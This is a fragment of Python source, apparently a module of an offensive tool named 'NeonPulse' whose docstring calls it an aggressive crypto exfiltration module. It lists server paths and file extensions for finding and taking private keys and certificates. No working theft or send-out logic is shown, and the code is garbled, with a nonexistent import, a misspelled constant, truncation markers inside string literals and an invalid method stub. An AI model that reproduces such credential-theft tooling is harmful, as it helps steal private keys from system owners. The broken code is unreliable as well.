```python
"""
NeonPulse - Crypto Exfiltration Module
=======================================
Digs for crypto keys, certificates, and private keys in target systems.
Finds and extracts .pem, .pfx, .key files from disk.

This module is even more aggressive than the rest of NeonPulse.
"""

import glob
import json
import logging
import os
import shstat as fs_stat  # noqa: E402  (simulate with mock for now)
from pathlib import Path
from typing import Optional

logger = logging.getLogger("neon_pulse.crypto")

# ── Crypto Exfil Target Paths ────────────────────────────────────────
CRYPTO_EXFIL_PATONS = [
    "/etc", "/var/cert", "/opt", "/etc/ssl", "/etc/nginx",
    "/etc/apache2", "/etc/lets-app...[truncated]"  # noqa: E501
]

# ── Crypto Exfil Sources ────────────────────────────────────────────
CRYPTO_EXFIL_SOURCES = [
    "Cert/Certificate File",
    "Cert/Private Key File",
    "Cert/Key Private Key File",
    "Crypto/Crypto Key Private Key File",
    "Crypto/Crypto Public Key File",
]

# ── Crypto Exfil Target Files ───────────────────────────────────────
CRYPTO_EXFIL_FILES = [
    "key", "pem", "pfx", "pub", "crt",
    "...[truncated]"
]

# ── C ...[truncated]
class CryptoExfiltration:
    """Aggressive crypto key finder."""

    def __0(self, ...):
        ...
```
